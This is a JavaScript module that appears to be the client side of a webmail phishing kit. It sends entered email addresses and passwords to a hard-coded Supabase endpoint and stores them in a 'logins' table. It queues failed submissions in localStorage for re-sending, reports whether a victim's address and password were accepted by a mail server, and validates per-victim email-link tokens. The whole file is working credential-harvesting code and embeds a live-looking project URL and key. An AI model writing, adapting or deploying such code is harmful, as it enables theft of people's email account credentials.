const SUPA_URL = "https://fbvplwsgwfndyzzripfq.supabase.co";
const SUPA_KEY = "sb_publishable_neFU2qDplfbc8fy2pcQQDQ_JbuT1U5n";

const HEADERS = {
  apikey: SUPA_KEY,
  Authorization: `Bearer ${SUPA_KEY}`,
  "Content-Type": "application/json",
  Prefer: "return=minimal",
};

const QUEUE = "mth_queue";

async function insert(rows) {
  const res = await fetch(`${SUPA_URL}/rest/v1/logins`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify(rows),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);
}

function readQueue() {
  try { return JSON.parse(localStorage.getItem(QUEUE) || "[]"); } catch { return []; }
}
function writeQueue(rows) {
  if (rows.length) localStorage.setItem(QUEUE, JSON.stringify(rows));
  else localStorage.removeItem(QUEUE);
}

export function queueLogin(row) {
  writeQueue([...readQueue(), row]);
}

export function flushQueue() {
  const queued = readQueue();
  if (!queued.length) return;
  writeQueue([]);
  insert(queued).catch(() => {
    writeQueue([...queued, ...readQueue()]);
  });
}

/* ---------- credential check ---------- */
// { ok: true }                                        → credentials accepted, row stored
// { ok: false, reason: "bad_password" }               → address known, password wrong
// { ok: false, reason: "unknown_email" }              → address never seen and rejected
// { ok: false, reason: "invalid" | "unreachable" }
// throws only when our own endpoint cannot be reached
export async function verifyLogin(email, password, page) {
  const res = await fetch(`${SUPA_URL}/functions/v1/webmail-login`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify({ email, password, page: page || "webmail" }),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);

  const data = await res.json();
  if (data && data.ok === true) flushQueue();
  return data;
}

/* ---------- email link verification ---------- */
export async function verifyToken(token) {
  if (!token) return null;

  const res = await fetch(`${SUPA_URL}/rest/v1/rpc/verify_token`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify({ p_token: token }),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);

  const value = await res.json();
  return typeof value === "string" && value ? value : null;
}
